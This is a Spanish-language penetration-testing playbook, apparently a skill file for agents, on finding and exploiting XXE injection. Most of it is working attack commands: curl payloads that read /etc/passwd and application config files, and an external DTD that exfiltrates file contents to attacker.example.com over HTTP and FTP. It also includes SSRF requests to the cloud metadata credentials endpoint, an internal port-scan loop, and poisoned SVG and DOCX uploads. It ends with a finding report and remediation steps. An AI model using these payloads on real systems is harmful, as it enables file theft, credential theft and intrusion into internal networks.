---
name: pruebas-de-vulnerabilidades-de-inyeccion-xxe
description: Descubrimiento y explotación de vulnerabilidades de inyección XML External
  Entity para leer archivos del servidor, realizar SSRF y exfiltrar datos durante
  pruebas de penetración autorizadas.
domain: cybersecurity
subdomain: web-application-security
tags:
- pruebas-de-penetracion
- xxe
- inyeccion-xml
- owasp
- seguridad-web
- burpsuite
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1048
---

# Pruebas de vulnerabilidades de inyección XXE

## Cuándo utilizar

- Durante pruebas de penetración autorizadas cuando la aplicación procesa entradas XML (APIs SOAP, carga de archivos, fuentes RSS)
- Al probar APIs que aceptan `Content-Type: application/xml` o `text/xml`
- Para evaluar analizadores XML en funcionalidades de carga de archivos (DOCX, XLSX, SVG, PDF)
- Al evaluar servicios web basados en SOAP en busca de inyección de entidades
- Durante evaluaciones de seguridad de aplicaciones empresariales que utilizan configuración XML

## Requisitos previos

- **Autorización**: Acuerdo escrito de pruebas de penetración para el objetivo
- **Burp Suite Professional**: Para interceptar y modificar solicitudes XML
- **XXEinjector**: Herramienta automatizada de explotación XXE (`git clone https://github.com/enjoiz/XXEinjector.git`)
- **Servidor fuera de banda (out-of-band)**: Burp Collaborator o interactsh para detección de XXE ciego
- **curl**: Para creación y envío manual de cargas útiles
- **Python**: Para levantar un servidor de alojamiento de DTD

## Flujo de trabajo

### Paso 1: Identificar puntos de procesamiento XML

Encuentre todos los endpoints de la aplicación que acepten o procesen datos XML.

```bash
# Look for XML content types in Burp proxy history
# Filter for: Content-Type: application/xml, text/xml, application/soap+xml

# Test if JSON endpoints also accept XML
# Original JSON request:
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"search":"test"}' \
  "https://target.example.com/api/search"

# Try converting to XML:
curl -s -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><root><search>test</search></root>' \
  "https://target.example.com/api/search"

# Check file upload endpoints for XML-based formats
# DOCX, XLSX, PPTX, SVG, PDF, XML, RSS, ATOM, SOAP
# These all contain XML that may be parsed server-side

# Check for SOAP endpoints
curl -s -X POST \
  -H "Content-Type: text/xml" \
  -H "SOAPAction: \"\"" \
  -d '<?xml version="1.0"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><test/></soap:Body></soap:Envelope>' \
  "https://target.example.com/ws/service"
```

### Paso 2: Probar XXE básico con recuperación de archivos

Inyecte entidades XML para leer archivos locales del servidor.

```bash
# Basic XXE payload to read /etc/passwd
curl -s -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><search>&xxe;</search></root>' \
  "https://target.example.com/api/search"

# Windows file read
curl -s -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">
]>
<root><search>&xxe;</search></root>' \
  "https://target.example.com/api/search"

# Read application configuration files
curl -s -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///var/www/html/config.php">
]>
<root><search>&xxe;</search></root>' \
  "https://target.example.com/api/search"

# PHP filter wrapper for base64 encoding (avoids XML parsing errors)
curl -s -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/config.php">
]>
<root><search>&xxe;</search></root>' \
  "https://target.example.com/api/search"
```

### Paso 3: Probar XXE ciego con detección fuera de banda

Cuando el valor de la entidad no se refleja en la respuesta, utilice técnicas fuera de banda.

```bash
# Blind XXE with HTTP callback (use Burp Collaborator or interactsh)
# Start interactsh: interactsh-client
# Use the generated domain: abc123.oast.fun

curl -s -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://abc123.oast.fun/xxe-test">
]>
<root><search>&xxe;</search></root>' \
  "https://target.example.com/api/search"

# Check interactsh/Collaborator for incoming DNS or HTTP requests

# Blind XXE with DNS exfiltration
curl -s -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://xxe-confirmed.abc123.oast.fun">
]>
<root><search>&xxe;</search></root>' \
  "https://target.example.com/api/search"

# Blind XXE via parameter entities (when regular entities are blocked)
curl -s -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://abc123.oast.fun/xxe-param">
  %xxe;
]>
<root><search>test</search></root>' \
  "https://target.example.com/api/search"
```

### Paso 4: Exfiltrar datos mediante XXE fuera de banda

Utilice un DTD externo para extraer contenido de archivos mediante solicitudes HTTP.

```bash
# Host a malicious DTD file on attacker server
# Create file: evil.dtd
cat > /tmp/evil.dtd << 'EOF'
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.example.com/?data=%file;'>">
%eval;
%exfil;
EOF

# Host the DTD
cd /tmp && python3 -m http.server 8888 &

# Send the XXE payload referencing the external DTD
curl -s -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "http://attacker.example.com:8888/evil.dtd">
  %dtd;
]>
<root><search>test</search></root>' \
  "https://target.example.com/api/search"

# For multi-line file exfiltration, use FTP protocol
# evil-ftp.dtd:
cat > /tmp/evil-ftp.dtd << 'EOF'
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'ftp://attacker.example.com/%file;'>">
%eval;
%exfil;
EOF

# Use xxeserv or similar FTP listener to capture multi-line output
# python3 xxeserv.py --ftp --port 2121
```

### Paso 5: Probar XXE mediante carga de archivos

Pruebe el análisis XML en la funcionalidad de carga de documentos.

```bash
# SVG file with XXE
cat > /tmp/xxe.svg << 'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <text x="0" y="20">&xxe;</text>
</svg>
EOF

# Upload the SVG
curl -s -X POST \
  -F "file=@/tmp/xxe.svg;type=image/svg+xml" \
  -b "session=abc123" \
  "https://target.example.com/api/upload/avatar"

# DOCX file with XXE (DOCX is a ZIP containing XML files)
mkdir -p /tmp/xxe-docx
cd /tmp/xxe-docx
# Unzip a legitimate .docx file
unzip /tmp/template.docx -d /tmp/xxe-docx

# Inject XXE into [Content_Types].xml or document.xml
# Add DTD with external entity to document.xml
# Repackage: cd /tmp/xxe-docx && zip -r /tmp/malicious.docx *

# XLSX with XXE (same technique as DOCX)
# Inject into xl/sharedStrings.xml or [Content_Types].xml
```

### Paso 6: Probar XXE para falsificación de solicitudes del lado del servidor (SSRF)

Use XXE para hacer que el servidor envíe solicitudes a servicios internos.

```bash
# SSRF via XXE to cloud metadata
curl -s -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<root><search>&xxe;</search></root>' \
  "https://target.example.com/api/search"

# Internal port scanning via XXE
for port in 22 80 443 3306 5432 6379 8080 8443 9200; do
  echo -n "Port $port: "
  curl -s -X POST --max-time 5 \
    -H "Content-Type: application/xml" \
    -d "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://127.0.0.1:$port/\">]><root><search>&xxe;</search></root>" \
    "https://target.example.com/api/search" | head -c 100
  echo
done

# Access internal services
curl -s -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://internal-admin.local:8080/admin">
]>
<root><search>&xxe;</search></root>' \
  "https://target.example.com/api/search"
```

## Conceptos clave

| Concepto | Descripción |
|----------|-------------|
| **Entidad externa XML** | Una entidad definida en un DTD que hace referencia a recursos externos mediante las palabras clave `SYSTEM` o `PUBLIC` |
| **DTD (Definición de tipo de documento)** | Define la estructura y los elementos legales de un documento XML, incluidas las declaraciones de entidades |
| **Entidad interna** | Entidad definida con un valor directamente en el DTD (`<!ENTITY name "value">`) |
| **Entidad externa** | Entidad que carga contenido desde una URI (`<!ENTITY name SYSTEM "uri">`) |
| **Entidad de parámetro** | Entidad utilizada dentro del propio DTD, precedida por `%` (`<!ENTITY % name SYSTEM "uri">`) |
| **XXE ciego** | XXE donde los valores de entidad no se reflejan en la respuesta, requiriendo exfiltración fuera de banda |
| **Billion Laughs (DoS)** | Ataque de expansión recursiva de entidades que provoca consumo exponencial de memoria |
| **XXE a SSRF** | Uso de XXE para hacer que el servidor envíe solicitudes HTTP a servicios internos o externos |

## Herramientas y sistemas

| Herramienta | Propósito |
|-------------|-----------|
| **Burp Suite Professional** | Intercepción, modificación de solicitudes y Collaborator para detección OOB |
| **XXEinjector** | Explotación automatizada de XXE con capacidades de exfiltración de archivos y SSRF |
| **interactsh** | Servidor de interacción fuera de banda para detectar callbacks de XXE ciego |
| **xxeserv** | Servidor FTP/HTTP dedicado para exfiltración de datos XXE |
| **OWASP ZAP** | Escaneo automatizado de XXE en modo de escaneo activo |
| **DTD-Finder** | Descubre archivos DTD en el servidor para inyección de entidades |

## Escenarios comunes

### Escenario 1: Lectura de archivos en API SOAP
Un servicio web SOAP procesa entradas XML sin deshabilitar entidades externas. Inyectar un DTD con una entidad `SYSTEM` en el cuerpo SOAP lee `/etc/passwd` y lo devuelve en la respuesta SOAP.

### Escenario 2: XXE ciego en carga de SVG
Una función de carga de imágenes acepta archivos SVG. El SVG se analiza en el servidor para generar miniaturas. Mediante una carga útil XXE ciega en el SVG, los archivos del servidor se exfiltran a través de solicitudes HTTP fuera de banda.

### Escenario 3: Cambio de Content-Type de JSON a XML
Una API REST usa principalmente JSON pero el analizador XML también está habilitado. Cambiar `Content-Type` a `application/xml` y enviar una carga útil XXE expone archivos del servidor a través de la respuesta de la API.

### Escenario 4: XXE en procesamiento de DOCX
Una función de carga de currículums procesa archivos DOCX. Inyectar XXE en el archivo `[Content_Types].xml` dentro del archivo DOCX desencadena la lectura de archivos cuando el documento se analiza en el servidor.

## Formato de salida

```
## XXE Injection Finding

**Vulnerability**: XML External Entity (XXE) Injection
**Severity**: Critical (CVSS 9.1)
**Location**: POST /api/search (Content-Type: application/xml)
**OWASP Category**: A05:2021 - Security Misconfiguration

### Reproduction Steps
1. Send POST request to /api/search with Content-Type: application/xml
2. Include DTD with external entity: <!ENTITY xxe SYSTEM "file:///etc/passwd">
3. Reference entity in XML body: <search>&xxe;</search>
4. Server returns file contents in the response

### Confirmed Impact
- Local file read: /etc/passwd, /etc/hostname, application config files
- SSRF: Accessed AWS metadata at 169.254.169.254
- Internal network scanning: Identified internal services on ports 3306, 6379, 8080

### Files Retrieved
| File | Contents Summary |
|------|-----------------|
| /etc/passwd | 42 user accounts, service accounts identified |
| /var/www/html/config.php | Database credentials in plaintext |
| /etc/hostname | Internal hostname: prod-web-01 |

### Recommendation
1. Disable external entity processing in the XML parser
2. Disable DTD processing entirely if not required
3. Use JSON instead of XML where possible
4. Implement input validation to reject DTD declarations in XML input
5. Apply least-privilege file system permissions for the web server user
```
